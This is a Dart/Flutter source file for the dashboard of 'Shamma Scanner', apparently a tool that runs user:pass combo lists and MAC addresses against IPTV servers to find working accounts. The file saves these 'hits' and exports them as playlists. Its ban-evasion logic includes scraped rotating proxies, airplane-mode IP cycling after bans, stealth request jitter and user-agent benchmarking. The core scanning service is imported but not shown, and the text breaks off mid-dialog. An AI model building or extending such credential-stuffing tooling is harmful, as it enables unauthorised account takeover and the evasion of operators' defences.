// ignore_for_file: avoid_print
import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:math' show max, Random;
import 'package:flutter/foundation.dart';
import 'package:flutter/material.dart';
import 'package:wakelock_plus/wakelock_plus.dart';
import 'package:flutter/services.dart';
import 'package:audioplayers/audioplayers.dart';
import 'package:file_picker/file_picker.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'package:package_info_plus/package_info_plus.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:executor/executor.dart';
import '../services/scanner_service.dart';
import '../services/theme_provider.dart';
import '../services/mac_learning_service.dart';
import '../services/media_counter_service.dart';
import '../services/scan_foreground_service.dart';
import '../services/ai_manager.dart';
import '../services/telegram_notifier.dart';
import '../services/proxy_manager.dart';
import '../services/proxy_scraper.dart';
import '../services/translations.dart';
import '../services/server_info_service.dart';
import '../services/network_status_service.dart';
import '../services/notification_service.dart';
import '../services/scan_checkpoint_service.dart';
import '../services/ua_benchmark_service.dart';
import '../services/account_library_service.dart';
import 'package:share_plus/share_plus.dart';
import 'package:url_launcher/url_launcher.dart';
import 'player_screen.dart';
import 'library_screen.dart';
import '../utils/format_utils.dart';
import '../utils/hits_dir.dart';
import '../widgets/info_row.dart';

// ── Presets sons intégrés ────────────────────────────────────────────────────
const _kSoundPresets = [
  {'name': 'AK-47',  'file': 'AK-47.mp3',  'emoji': '🔫'},
  {'name': 'Gun',    'file': 'gun.mp3',     'emoji': '💥'},
  {'name': 'Laugh',  'file': 'laugh.mp3',   'emoji': '😂'},
  {'name': 'Bass',   'file': 'bass.mp3',    'emoji': '🎵'},
  {'name': 'Ching',  'file': 'ching.mp3',   'emoji': '💰'},
  {'name': 'Sek',    'file': 'Sek.mp3',     'emoji': '🎙️'},
  {'name': 'STBMAX', 'file': 'STBMAX.mp3',  'emoji': '📺'},
];
// Dossier externe où l'utilisateur peut placer ses fichiers son
const _kExternalSoundsDir = '/storage/emulated/0/Hits/Shamma Scanner/sounds';

class DashboardScreen extends StatefulWidget {
  final String server;
  final String serverType;
  final List<String> combos;
  final ProxyManager proxyManager;
  final int threads;
  final String language;
  final AIManager aiManager;
  final TelegramNotifier telegram;
  final bool useProxies;
  final String scannerName;
  final String? comboFileName;
  final bool isExtreme;
  final String? portalEndpoint;
  final String? forcedUaName;

  const DashboardScreen({
    super.key, required this.server, required this.serverType,
    required this.combos, required this.proxyManager, required this.threads,
    required this.language, required this.aiManager, required this.telegram,
    required this.useProxies, required this.scannerName, this.comboFileName,
    this.isExtreme = false, this.portalEndpoint, this.forcedUaName,
  });

  @override
  State<DashboardScreen> createState() => _DashboardScreenState();
}

class _DashboardScreenState extends State<DashboardScreen> with SingleTickerProviderStateMixin {
  String t(String key) => Translations.t(widget.language, key);

  final ScannerService _scanner = ScannerService();
  final AudioPlayer _hitPlayer = AudioPlayer();
  late AnimationController _pulseCtrl;
  late Animation<double> _pulseAnim;
  bool _soundEnabled = true;
  bool _expiryNotifEnabled = true;  // v6.9.79 — rappels J-7 / J-1
  double _soundVolume = 1.0;
  String? _customSoundPath;
  String? _presetSoundName; // ex: 'AK-47', 'Gun', etc.
  String _soundsDirPath = _kExternalSoundsDir; // résolu au démarrage
  bool _isScanning = false;
  // Auto-throttle anti-512 : état courant pour l'indicateur UI.
  int _autoThrottleMs = 0;
  bool _autoThrottleActive = false;

  // Canal natif de lecture de la température batterie (cap thermique Android).
  static const _thermalChannel = MethodChannel('com.shamma.scanner/thermal');
  Future<void> _readBatteryTemp() async {
    try {
      final t = await _thermalChannel.invokeMethod<double>('temp');
      if (t != null) ScannerService.updateThermal(t);
    } catch (_) {
      // Canal absent (desktop) ou erreur → pas de cap thermique.
      ScannerService.updateThermal(0);
    }
  }
  bool _airplaneModeEnabled = false;
  int _airplaneCooldownSec = 60;
  int _banThresholdBeforeToggle = 1;
  int _banCount = 0;
  DateTime? _lastAirplaneToggle;
  // ── Bandeau VPN/proxy requis (v6.9.4) ──────────────────────────────────
  // On regarde la toute première fenêtre du scan : si parmi les N premières
  // tentatives on ne voit AUCUN signal positif (HIT, 200, 404) et qu'au
  // moins K sont des BAN/WAF/CF-origin/FAIL, c'est que l'IP ou le proxy est
  // grillé — on avertit l'utilisateur plutôt que de laisser tourner 500 MACs.
  int _vpnEarlyWindow = 0;        // compte des MACs testés tant que la fenêtre dure
  int _vpnEarlyBans = 0;          // dont bannis / WAF / CF-origin / FAIL / T/O
  bool _vpnEarlyPositiveSeen = false; // true dès un HIT ou un code 2xx/404
  bool _showVpnBanner = false;
  static const int _vpnEarlyWindowSize = 20;
  static const int _vpnEarlyBanTrigger = 15;
  Set<String> _hitLangFilters = {'ALL'};
  bool _smartBouquetOnly = false;
  int _minLiveFilter = 0;
  String _hitSortOrder = 'default';
  bool _dedupByHost = false;
  bool _expireSoonOnly = false; // v6.9.72 — filtre « expire bientôt » (<30j)
  bool _groupByPortal = false; // v6.9.73 — vue groupée par portail
  final Set<String> _collapsedPortals = {};
  String _hitSearch = ''; // v6.9.74 — recherche dans la page Hits
  final TextEditingController _hitSearchCtrl = TextEditingController();
  int _tested = 0;
  int _hits = 0;
  int _expired = 0;
  int _invalid = 0;
  int _errors = 0;

  bool _checkExpiryRunning = false;

  // Timeout global par MAC : libère le thread même si le serveur ne répond jamais.
  Duration get _macTimeout {
    if (widget.isExtreme) return const Duration(seconds: 10);
    if (widget.useProxies) return const Duration(seconds: 45);
    return Duration(seconds: ScannerService.networkTimeoutSec + 20);
  }
  final List<Map<String, dynamic>> _foundHits = [];
  final List<Map<String, dynamic>> _liveLogs = [];

  // ── Console Live Pro ─────────────────────────────────────────────────────
  final ScrollController _logScrollCtrl = ScrollController();
  bool _logAutoScroll = true;

  DateTime _startTime = DateTime.now();
  int _cpm = 0;
  final List<int> _cpmHistory = [];

  bool _isPaused = false;

  // ── Auto-refresh proxies ─────────────────────────────────────────────────
  Timer? _proxyRefreshTimer;
  bool _proxyRefreshing = false;
  // v6.9.31 — Rafraîchissement manuel du badge réseau (clic sur le badge en
  // haut à droite après un changement de VPN).
  bool _netRefreshing = false;

  // ── Statut réseau (VPN/Proxy/Hosting + pays) ─────────────────────────────
  NetworkStatus? _netStatus;
  Timer? _netStatusTimer;

  // ── UA Benchmark (auto-choisit le meilleur UA avant le scan MAG) ─────────
  bool _benchmarking = false;
  String? _autoForcedUa;
  bool _bestUaLocked = false; // UA gagnant déjà mémorisé pour ce scan

  // ── Pause silence (auto-pause après N secondes sans aucune réponse) ──────
  int _lastActivityMs = 0;
  bool _autoPaused = false;
  static const _silenceThresholdMs = 30 * 1000;

  // ── Checkpoint (reprise d'un scan interrompu) ────────────────────────────
  String _firstCombo = '';
  String _lastCombo = '';
  int _checkpointSaveEvery = 100;

  // ── Compteur bibliothèque (badge sur l'icône) ────────────────────────────
  int _libCount = 0;

  // ── Bots actifs (1 slot par thread) ─────────────────────────────────────
  late List<Map<String, dynamic>> _botSlots;
  int _slotCounter = 0;

  int _consecutiveHits = 0;
  bool _isHoneypot = false;
  final List<bool> _last100 = [];
  final Set<String> _testedCombos = {};

  ServerInfo? _serverInfo;
  bool _serverAnalyzing = false;
  String _lastHttpCode = '';
  String _detectedPortalVersion = '';
  String _detectedPanelName = '';   // nom/marque panneau (get_panel_info)
  String _lastTestedMac = '';    // dernier combo/MAC testé
  String _lastHitMac = '';       // dernier MAC qui a hit (v6.9.66)
  List<MacPrefix> _winningPrefixes = []; // préfixes gagnants appris (v6.9.66)
  // v6.9.67 — quand la page Hits dédiée est ouverte, son StatefulBuilder.setState
  // est stocké ici pour que les filtres (qui mutent l'état du dashboard) la
  // rebâtissent aussi en direct.
  void Function(void Function())? _hitsSetInner;
  String _currentMagToken = ''; // dernier token MAG obtenu sur un hit
  String _detectedEndpointPath = ''; // chemin réel du portail (/portal.php, etc.)
  bool _stealthMode = false;
  int _stealthDelayMs = 1000;
  int _stealthJitterMs = 500;

  late bool _telegramEnabled;
  final _tgTokenCtrl = TextEditingController();
  final _tgChatCtrl = TextEditingController();

  @override
  void initState() {
    super.initState();
    _pulseCtrl = AnimationController(vsync: this, duration: const Duration(milliseconds: 900))..repeat(reverse: true);
    _pulseAnim = Tween<double>(begin: 0.3, end: 1.0).animate(CurvedAnimation(parent: _pulseCtrl, curve: Curves.easeInOut));
    _startTime = DateTime.now();
    _botSlots = List.generate(widget.threads, (i) => {'combo': '', 'status': 'IDLE', 'started': DateTime.now(), 'code': ''});
    _telegramEnabled = widget.telegram.enabled;
    _refreshWinningPrefixes();
    _loadSoundPrefs();
    _loadHitSortPref(); // v6.9.69
    NotificationService.init();
    _scanner.extremeMode = widget.isExtreme;
    _logScrollCtrl.addListener(() {
      // Si l'utilisateur remonte en haut (position 0), réactiver l'auto-scroll
      if (_logScrollCtrl.position.pixels <= 4) {
        if (!_logAutoScroll) setState(() => _logAutoScroll = true);
      } else {
        if (_logAutoScroll) setState(() => _logAutoScroll = false);
      }
    });
    _loadPersistedHits();
    _startScanWithThreads();
    _analyzeServerInBackground();
    if (widget.useProxies && ProxyScraper.autoRefreshEnabled) {
      _startProxyAutoRefresh();
    }
    _refreshNetworkStatus();
    _netStatusTimer = Timer.periodic(const Duration(minutes: 2), (_) => _refreshNetworkStatus());
    _refreshLibCount();
  }

  Future<void> _refreshLibCount() async {
    final n = await AccountLibraryService.count();
    if (!mounted) return;
    setState(() => _libCount = n);
  }

  Future<void> _openLibrary() async {
    await Navigator.push(context, MaterialPageRoute(
      builder: (_) => LibraryScreen(language: widget.language),
    ));
    _refreshLibCount();
  }

  Future<void> _refreshNetworkStatus({bool manual = false}) async {
    if (manual) {
      if (_netRefreshing) return;
      if (mounted) setState(() => _netRefreshing = true);
    }
    // Bypass du cache pour refléter un changement de VPN immédiat.
    final s = await NetworkStatusService.fetch(force: manual);
    if (!mounted) return;
    setState(() {
      if (s != null) _netStatus = s;
      if (manual) _netRefreshing = false;
    });
    if (manual && s != null) {
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text('✓ ${s.flag} ${s.country} · ${s.isp} · IP ${s.ip}'),
            duration: const Duration(seconds: 3)),
      );
    } else if (manual && s == null) {
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text(t('db_cant_get_ip')),
            duration: const Duration(seconds: 2)),
      );
    }
  }

  Widget _buildNetBadge(NetworkStatus s) {
    final (Color color, IconData icon, String label) = s.isVpn
        ? (Colors.cyanAccent, Icons.vpn_lock, 'VPN')
        : s.isProxy
            ? (Colors.orangeAccent, Icons.swap_horiz, 'PROXY')
            : s.isHosting
                ? (Colors.amberAccent, Icons.cloud, 'HOSTING')
                : (Colors.white54, Icons.public, 'DIRECT');
    final ispShort = s.isp.length > 14 ? '${s.isp.substring(0, 14)}…' : s.isp;
    // v6.9.31 — Badge cliquable : rafraîchit l'IP affichée après un changement
    // de VPN. Un spinner remplace l'icône pendant la vérif. Tooltip mis à jour
    // pour indiquer explicitement le geste.
    return Tooltip(
      message: '${s.country} · ${s.isp}\nIP ${s.ip}\n(cliquer pour rafraîchir)',
      child: InkWell(
        onTap: _netRefreshing ? null : () => _refreshNetworkStatus(manual: true),
        borderRadius: BorderRadius.circular(3),
        child: Container(
          padding: const EdgeInsets.symmetric(horizontal: 6, vertical: 1),
          decoration: BoxDecoration(
            color: color.withValues(alpha: 0.12),
            border: Border.all(color: color.withValues(alpha: 0.5), width: 0.7),
            borderRadius: BorderRadius.circular(3),
          ),
          child: Row(mainAxisSize: MainAxisSize.min, children: [
            Text(s.flag, style: const TextStyle(fontSize: 10)),
            const SizedBox(width: 4),
            if (_netRefreshing)
              SizedBox(width: 10, height: 10,
                  child: CircularProgressIndicator(strokeWidth: 1.4, color: color))
            else
              Icon(icon, size: 10, color: color),
            const SizedBox(width: 3),
            Text(label,
                style: TextStyle(color: color, fontSize: 9, fontWeight: FontWeight.bold, letterSpacing: 0.5)),
            if (ispShort.isNotEmpty) ...[
              const SizedBox(width: 4),
              Text('· $ispShort',
                  style: TextStyle(color: color.withValues(alpha: 0.75), fontSize: 9)),
            ],
            const SizedBox(width: 4),
            Icon(Icons.refresh,
                size: 10, color: color.withValues(alpha: 0.6)),
          ]),
        ),
      ),
    );
  }

  @override
  void dispose() {
    _pulseCtrl.dispose();
    _tgTokenCtrl.dispose();
    _tgChatCtrl.dispose();
    _hitPlayer.dispose();
    _logScrollCtrl.dispose();
    _hitSearchCtrl.dispose();
    _proxyRefreshTimer?.cancel();
    _netStatusTimer?.cancel();
    super.dispose();
  }

  void _startProxyAutoRefresh() {
    _proxyRefreshTimer = Timer.periodic(const Duration(seconds: 45), (_) async {
      if (!mounted || _proxyRefreshing || !_isScanning) return;
      final pm = widget.proxyManager;
      final total = pm.total;
      if (total == 0) return;
      final active = pm.activeCount;
      // Déclenche le rechargement si moins de 15 % du pool est actif ou < 30 proxies
      if (active > total * 0.15 && active >= 30) return;
      setState(() => _proxyRefreshing = true);
      if (mounted) {
        ScaffoldMessenger.of(context).showSnackBar(
          SnackBar(
            content: Row(children: [
              const SizedBox(width: 16, height: 16, child: CircularProgressIndicator(strokeWidth: 2, color: Colors.white)),
              const SizedBox(width: 10),
              Text(t('dash_proxy_pool_low')),
            ]),
            duration: Duration(seconds: 8),
            backgroundColor: Color(0xFF004D40),
          ),
        );
      }
      try {
        final fresh = await ProxyScraper.scrapeByTypes(ProxyScraper.autoRefreshTypes);
        if (!mounted) return;
        final added = pm.mergeFromLines(fresh);
        ProxyScraper.invalidateCache(); // force re-scrape au prochain cycle
        if (mounted && added > 0) {
          ScaffoldMessenger.of(context).showSnackBar(
            SnackBar(
              content: Text('✅ +$added proxies ajoutés (pool : ${pm.total})'),
              duration: const Duration(seconds: 4),
              backgroundColor: const Color(0xFF1B5E20),
            ),
          );
        }
      } catch (_) {}
      if (mounted) setState(() => _proxyRefreshing = false);
    });
  }

  // v6.9.69 — Tri par défaut persisté : 'default' | 'live_desc' | 'vod_desc' | 'exp_desc'.
  Future<void> _loadHitSortPref() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final v = prefs.getString('hit_sort_order') ?? 'default';
      if (mounted) setState(() => _hitSortOrder = v);
    } catch (_) {}
  }

  Future<void> _saveHitSortPref(String v) async {
    try {
      final prefs = await SharedPreferences.getInstance();
      await prefs.setString('hit_sort_order', v);
    } catch (_) {}
  }

  String _hitSortLabel(String code) {
    switch (code) {
      case 'live_desc': return '📺 Live ↓';
      case 'vod_desc':  return '🎬 VOD ↓';
      case 'exp_desc':  return '⏳ Expiry';
      default:          return t('dash_sort_default');
    }
  }

  void _showSortPicker() {
    const options = [
      ('default',   'dash_sort_default'),
      ('live_desc', 'dash_sort_live'),
      ('vod_desc',  'dash_sort_vod'),
      ('exp_desc',  'dash_sort_expiry'),
    ];
    showModalBottomSheet(
      context: context,
      backgroundColor: const Color(0xFF0D1A26),
      shape: const RoundedRectangleBorder(borderRadius: BorderRadius.vertical(top: Radius.circular(16))),
      builder: (ctx) => SafeArea(
        child: Column(mainAxisSize: MainAxisSize.min, children: [
          Container(margin: const EdgeInsets.only(top: 8, bottom: 4), width: 36, height: 4,
              decoration: BoxDecoration(color: Colors.white24, borderRadius: BorderRadius.circular(2))),
          Padding(padding: const EdgeInsets.symmetric(vertical: 6),
            child: Text(t('dash_sort_title'), style: const TextStyle(color: Colors.white70, fontWeight: FontWeight.bold, fontSize: 13))),
          const Divider(color: Colors.white10, height: 1),
          for (final (code, key) in options)
            ListTile(
              leading: Icon(_hitSortOrder == code ? Icons.radio_button_checked : Icons.radio_button_off,
                color: _hitSortOrder == code ? Colors.amber : Colors.white38, size: 20),
              title: Text(t(key), style: const TextStyle(color: Colors.white, fontSize: 13)),
              onTap: () {
                Navigator.pop(ctx);
                _hitsSetState(() => _hitSortOrder = code);
                _saveHitSortPref(code);
              },
            ),
          const SizedBox(height: 8),
        ]),
      ),
    );
  }

  // v6.9.69 — Export des hits visibles en .m3u / portal.txt / xtream.json.
  void _showExportSheet() {
    final hits = _filteredHits;
    if (hits.isEmpty) return;
    showModalBottomSheet(
      context: context,
      backgroundColor: const Color(0xFF0D1A26),
      shape: const RoundedRectangleBorder(borderRadius: BorderRadius.vertical(top: Radius.circular(16))),
      builder: (ctx) => SafeArea(
        child: Column(mainAxisSize: MainAxisSize.min, children: [
          Container(margin: const EdgeInsets.only(top: 8, bottom: 4), width: 36, height: 4,
              decoration: BoxDecoration(color: Colors.white24, borderRadius: BorderRadius.circular(2))),
          Padding(padding: const EdgeInsets.symmetric(vertical: 6),
            child: Text('${t('dash_export_title')} (${hits.length})',
              style: const TextStyle(color: Colors.white70, fontWeight: FontWeight.bold, fontSize: 13))),
          const Divider(color: Colors.white10, height: 1),
          ListTile(
            leading: const Icon(Icons.playlist_play, color: Colors.purpleAccent, size: 20),
            title: Text(t('dash_export_m3u_fmt'), style: const TextStyle(color: Colors.white, fontSize: 13)),
            subtitle: const Text('.m3u (Xtream uniquement)', style: TextStyle(color: Colors.white38, fontSize: 11)),
            onTap: () { Navigator.pop(ctx); _exportHitsAs('m3u'); },
          ),
          ListTile(
            leading: const Icon(Icons.dvr, color: Colors.cyanAccent, size: 20),
            title: Text(t('dash_export_portal'), style: const TextStyle(color: Colors.white, fontSize: 13)),
            subtitle: const Text('portal.txt (MAG uniquement)', style: TextStyle(color: Colors.white38, fontSize: 11)),
            onTap: () { Navigator.pop(ctx); _exportHitsAs('portal'); },
          ),
          ListTile(
            leading: const Icon(Icons.code, color: Colors.amberAccent, size: 20),
            title: Text(t('dash_export_json'), style: const TextStyle(color: Colors.white, fontSize: 13)),
            subtitle: const Text('hits.json (tout)', style: TextStyle(color: Colors.white38, fontSize: 11)),
            onTap: () { Navigator.pop(ctx); _exportHitsAs('json'); },
          ),
          const SizedBox(height: 8),
        ]),
      ),
    );
  }

  Future<void> _exportHitsAs(String fmt) async {
    final hits = _filteredHits;
    if (hits.isEmpty) return;
    final buf = StringBuffer();
    String ext = fmt == 'portal' ? 'txt' : (fmt == 'json' ? 'json' : 'm3u');
    if (fmt == 'm3u') {
      buf.writeln('#EXTM3U');
      for (final h in hits) {
        if (h['type'] == 'mag') continue;
        final m3u = (h['m3u'] ?? '').toString();
        if (m3u.isEmpty) continue;
        final user = h['user'] ?? '';
        final host = (h['host'] ?? '').toString().replaceFirst(RegExp(r'^https?://'), '');
        buf.writeln('# $user @ $host  (live=${h['live']}  vod=${h['vod']}  exp=${h['exp']})');
        buf.writeln(m3u);
      }
    } else if (fmt == 'portal') {
      for (final h in hits) {
        if (h['type'] != 'mag') continue;
        final mac = h['mac'] ?? '';
        final host = h['host'] ?? '';
        final exp = h['exp'] ?? '?';
        buf.writeln('$host | $mac | exp=$exp');
      }
    } else {
      final list = hits.map((h) => Map<String, dynamic>.from(h)).toList();
      buf.write(const JsonEncoder.withIndent('  ').convert(list));
    }
    if (buf.isEmpty) {
      if (mounted) ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text(t('dash_export_empty')), backgroundColor: Colors.orange));
      return;
    }
    try {
      final base = await getHitsBaseDir();
      final ts = DateTime.now().toIso8601String().replaceAll(':', '-').split('.').first;
      final file = File('$base/exports/shamma_hits_$ts.$ext');
      await file.parent.create(recursive: true);
      await file.writeAsString(buf.toString());
      await Share.shareXFiles([XFile(file.path)], text: 'Shamma Scanner — export hits (${hits.length})');
      if (mounted) ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text('✓ ${file.path}'), backgroundColor: Colors.green));
    } catch (e) {
      if (mounted) ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text('Export KO: $e'), backgroundColor: Colors.red));
    }
  }

  Future<void> _loadSoundPrefs() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final enabled = prefs.getBool('hit_sound_enabled') ?? true;
      NotificationService.windowsToastEnabled = prefs.getBool('windows_toast_enabled') ?? true;
      _expiryNotifEnabled = prefs.getBool('expiry_notif_enabled') ?? true;
      var path = prefs.getString('hit_sound_path');
      final preset = prefs.getString('hit_sound_preset');
      final airplane = prefs.getBool('airplane_mode_enabled') ?? false;
      final vol = prefs.getDouble('hit_sound_volume') ?? 1.0;
      final cooldown = prefs.getInt('airplane_cooldown_sec') ?? 60;
      final threshold = prefs.getInt('ban_threshold_toggle') ?? 1;
      final stealthOn = prefs.getBool('stealth_mode') ?? false;
      final stealthDelay = prefs.getInt('stealth_delay_ms') ?? 1000;
      final stealthJitter = prefs.getInt('stealth_jitter_ms') ?? 500;
      if (path != null && !File(path).existsSync()) path = null;
      if (mounted) {
        setState(() {
          _soundEnabled = enabled;
          _soundVolume = vol.clamp(0.0, 1.0);
          _customSoundPath = path;
          _presetSoundName = preset;
          _airplaneModeEnabled = airplane;
          _airplaneCooldownSec = cooldown;
          _banThresholdBeforeToggle = threshold;
          _stealthMode = stealthOn;
          _stealthDelayMs = stealthDelay;
          _stealthJitterMs = stealthJitter;
        });
      }
    } catch (_) {}
    _ensureSoundsDirCreated(); // non-bloquant : crée le dossier sons en arrière-plan
  }

  /// Résout le chemin du dossier sons selon la plateforme.
  Future<String> _resolveSoundsDirPath() async {
    if (Platform.isAndroid) return _kExternalSoundsDir;
    if (Platform.isWindows) {
      final hitsBase = await getHitsBaseDir();
      return '${Directory(hitsBase).parent.path}\\Sounds';
    }
    return _kExternalSoundsDir;
  }

  /// Crée le dossier sons s'il n'existe pas encore et met à jour _soundsDirPath.
  Future<void> _ensureSoundsDirCreated() async {
    try {
      final path = await _resolveSoundsDirPath();
      await Directory(path).create(recursive: true);
      if (mounted) setState(() => _soundsDirPath = path);
    } catch (_) {}
  }

  Future<void> _saveSoundPrefs() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      await prefs.setBool('hit_sound_enabled', _soundEnabled);
      await prefs.setBool('windows_toast_enabled', NotificationService.windowsToastEnabled);
      await prefs.setBool('expiry_notif_enabled', _expiryNotifEnabled);
      await prefs.setDouble('hit_sound_volume', _soundVolume);
      await prefs.setInt('airplane_cooldown_sec', _airplaneCooldownSec);
      await prefs.setInt('ban_threshold_toggle', _banThresholdBeforeToggle);
      await prefs.setBool('stealth_mode', _stealthMode);
      await prefs.setInt('stealth_delay_ms', _stealthDelayMs);
      await prefs.setInt('stealth_jitter_ms', _stealthJitterMs);
      if (_customSoundPath == null) {
        await prefs.remove('hit_sound_path');
      } else {
        await prefs.setString('hit_sound_path', _customSoundPath!);
      }
      if (_presetSoundName == null) {
        await prefs.remove('hit_sound_preset');
      } else {
        await prefs.setString('hit_sound_preset', _presetSoundName!);
      }
    } catch (_) {}
  }

  Future<void> _loadPersistedHits() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final key = 'hits_${widget.server.replaceAll(RegExp(r'[^a-zA-Z0-9]'), '_')}';
      final raw = prefs.getStringList(key);
      if (raw == null || raw.isEmpty) return;
      final loaded = <Map<String, dynamic>>[];
      for (final s in raw) {
        try {
          final m = Map<String, dynamic>.from(
            (s.split('|').asMap()..remove(0)).isEmpty ? {} : _decodeHitLine(s));
          if (m.isNotEmpty) loaded.add(m);
        } catch (_) {}
      }
      if (loaded.isNotEmpty && mounted) {
        setState(() {
          for (final h in loaded) {
            if (!_foundHits.any((e) =>
                e['user'] == h['user'] && e['pass'] == h['pass'] && e['mac'] == h['mac'])) {
              _foundHits.add(h);
            }
          }
          _hits = _foundHits.length;
        });
      }
    } catch (_) {}
  }

  Map<String, dynamic> _decodeHitLine(String s) {
    final parts = s.split('\x1F');
    if (parts.length < 7) return {};
    return {
      'type': parts[0], 'user': parts[1], 'pass': parts[2],
      'mac': parts[3], 'live': parts[4], 'vod': parts[5],
      'series': parts[6], 'exp': parts.length > 7 ? parts[7] : '',
      'host': parts.length > 8 ? parts[8] : '',
      'country': parts.length > 9 ? parts[9] : '',
      'hit_type': parts.length > 10 ? parts[10] : '',
    };
  }

  Future<void> _persistHit(Map<String, dynamic> hit) async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final key = 'hits_${widget.server.replaceAll(RegExp(r'[^a-zA-Z0-9]'), '_')}';
      final existing = prefs.getStringList(key) ?? [];
      final line = [
        hit['type'] ?? '', hit['user'] ?? '', hit['pass'] ?? '',
        hit['mac'] ?? '', hit['live'] ?? '0', hit['vod'] ?? '0',
        hit['series'] ?? '0', hit['exp'] ?? '',
        hit['host'] ?? '', hit['country'] ?? '',
        hit['hit_type'] ?? '',
      ].join('\x1F');
      existing.add(line);
      if (existing.length > 500) existing.removeAt(0);
      await prefs.setStringList(key, existing);
    } catch (_) {}
  }

  Future<void> _playHitSound() async {
    if (!_soundEnabled) return;
    try {
      await _hitPlayer.stop();
      await _hitPlayer.setVolume(_soundVolume);
      // 1. Fichier personnalisé (picker)
      if (_customSoundPath != null && File(_customSoundPath!).existsSync()) {
        await _hitPlayer.play(DeviceFileSource(_customSoundPath!));
        if (Platform.isAndroid) HapticFeedback.heavyImpact();
        return;
      }
      // 2. Preset son
      if (_presetSoundName != null) {
        final preset = _kSoundPresets.firstWhere((p) => p['name'] == _presetSoundName, orElse: () => {});
        if (preset.isNotEmpty) {
          // Dossier sons externe (Android + Windows) : priorité sur l'asset
          final extPath = '$_soundsDirPath/${preset['file']}';
          if (File(extPath).existsSync()) {
            await _hitPlayer.play(DeviceFileSource(extPath));
            if (Platform.isAndroid) HapticFeedback.heavyImpact();
            return;
          }
          // Fallback : asset embarqué
          await _hitPlayer.play(AssetSource('sounds/${preset['file']}'));
          if (Platform.isAndroid) HapticFeedback.heavyImpact();
          return;
        }
      }
      // 3. Son par défaut
      await _hitPlayer.play(AssetSource('hit.wav'));
      if (Platform.isAndroid) HapticFeedback.heavyImpact();
    } catch (_) {}
  }

  // ── Fenêtre VPN : alerte précoce proxy/IP grillé(e) (v6.9.4) ────────────
  void _vpnStreakUpdate({required bool isHit, required String code}) {
    if (_showVpnBanner) return;                   // déjà averti
    if (_vpnEarlyPositiveSeen) return;            // on a vu un signe de vie, on arrête d'écouter
    if (_vpnEarlyWindow >= _vpnEarlyWindowSize) return; // fenêtre dépassée
    // v6.9.43 — En mode extrême AVEC proxys, les fails précoces sont normaux
    // (proxys lents, serveurs qui rate-limit, 429 fréquents) : ne pas afficher
    // la bannière « IP grillée » qui s'affichait systématiquement à tort.
    if (widget.isExtreme && widget.useProxies) return;
    // v6.9.51 — En Xtream login:pass, un « FAIL » est une réponse HTTP normale
    // (user/pass invalide → auth:0) qui ne révèle AUCUN ban. 99.99 % des
    // essais sont des FAIL par design, donc le compteur se remplit en 20
    // combos quelle que soit la santé du pool. Ne pas déclencher la bannière.
    if (widget.serverType == 'xtream') return;
    _vpnEarlyWindow++;
    final c = code.toUpperCase();
    final positive = isHit || c.startsWith('200') || c.startsWith('404') || c.startsWith('512');
    if (positive) {
      _vpnEarlyPositiveSeen = true;
      return;
    }
    final isBan = c == 'BAN_IP' || c == 'BAN' || c == 'WAF' || c == 'FAIL' || c == 'T/O'
        || c.startsWith('CF-') || c.startsWith('429') || c.startsWith('430') || c.startsWith('503')
        || c.startsWith('502') || c.startsWith('520');
    if (isBan) _vpnEarlyBans++;
    if (_vpnEarlyBans >= _vpnEarlyBanTrigger) {
      _showVpnBanner = true;
    }
  }

  // ── Airplane mode anti-ban (Android uniquement) ─────────────────────────
  Future<void> _triggerAirplaneMode() async {
    if (!Platform.isAndroid) return;
    if (!_airplaneModeEnabled) return;
    if (_banCount < _banThresholdBeforeToggle) return;
    final now = DateTime.now();
    if (_lastAirplaneToggle != null &&
        now.difference(_lastAirplaneToggle!).inSeconds < _airplaneCooldownSec) return;
    _lastAirplaneToggle = now;
    _banCount = 0;
    _pushLog('—', '✈ AVION', 'airplane');
    try {
      final uri = Uri.parse('airplanetoggler://toggle');
      if (await canLaunchUrl(uri)) {
        await launchUrl(uri);
        if (mounted) ScaffoldMessenger.of(context).showSnackBar(SnackBar(
          duration: const Duration(seconds: 2),
          backgroundColor: const Color(0xFFE65100),
          content: Text(t('dash_airplane_toggled')),
        ));
        return;
      }
    } catch (_) {}
    // AirplaneToggler non installé → ouvrir les paramètres réseau manuellement
    if (mounted) {
      ScaffoldMessenger.of(context).showSnackBar(SnackBar(
        duration: const Duration(seconds: 5),
        backgroundColor: const Color(0xFF5D4037),
        content: Text(t('dash_airplane_install')),
      ));
      try {
        await launchUrl(
          Uri.parse('intent:#Intent;action=android.settings.AIRPLANE_MODE_SETTINGS;end'),
          mode: LaunchMode.externalApplication,
        );
      } catch (_) {}
    }
  }

  Future<void> _showSoundDialog() async {
    await showDialog(
      context: context,
      builder: (dialogContext) {
        return StatefulBuilder(
          builder: (dialogContext, setDialogState) {
            String activeName;
            if (_customSoundPath != null) {
              activeName = _customSoundPath!.split(RegExp(r'[\\/]')).last;
            } else if (_presetSoundName != null) {
              activeName = _presetSoundName!;
            } else {
              activeName = '${t('default_sound')} (hit.wav)';
            }
            return AlertDialog(
              backgroundColor: Colors.grey[900],
              title: Text(t('sound_settings'), style: const TextStyle(color: Colors.cyan)),
              content: SizedBox(
                width: double.maxFinite,
                child: SingleChildScrollView(
                child: Column(
                  mainAxisSize: MainAxisSize.min,
                  crossAxisAlignment: CrossAxisAlignment.start,
                  children: [
                    SwitchListTile(
                      contentPadding: EdgeInsets.zero,
                      title: Text(t('hit_sound'), style: const TextStyle(color: Colors.white)),
                      value: _soundEnabled,
                      activeThumbColor: Colors.green,
                      onChanged: (v) {
                        setDialogState(() => _soundEnabled = v);
                        setState(() => _soundEnabled = v);
                        _saveSoundPrefs();
                      },
                    ),
                    if (Platform.isWindows)
                      SwitchListTile(
                        contentPadding: EdgeInsets.zero,
                        title: Text(t('dash_toast_windows'), style: const TextStyle(color: Colors.white)),
                        subtitle: Text(t('dash_toast_subtitle'), style: const TextStyle(color: Colors.white38, fontSize: 11)),
                        value: NotificationService.windowsToastEnabled,
